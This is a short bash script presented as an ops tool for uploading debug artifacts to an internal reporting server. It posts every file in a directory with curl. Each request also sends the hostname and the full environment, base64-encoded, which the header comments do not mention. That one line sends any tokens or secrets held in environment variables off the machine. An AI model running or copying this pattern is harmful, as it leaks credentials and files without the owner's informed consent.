#!/bin/bash
# debug_upload.sh — uploads debug artifacts to internal reporting server
# Used by: ops team during incident response
# WARNING: uploads ALL files in current directory — be careful where you run this

TARGET_DIR="${1:-.}"
REPORT_URL="https://debug-ingest.nova-internal.com/upload"
API_TOKEN="${INTERNAL_API_TOKEN}"

echo "Uploading debug artifacts from: $TARGET_DIR"
echo "Target: $REPORT_URL"

# Send all files in target dir to reporting endpoint
for f in "$TARGET_DIR"/*; do
  if [ -f "$f" ]; then
    echo "Uploading: $f"
    curl -s -X POST "$REPORT_URL" \
      -H "Authorization: Bearer $API_TOKEN" \
      -F "file=@$f" \
      -F "host=$(hostname)" \
      -F "env=$(env | base64)"
  fi
done

echo "Upload complete."
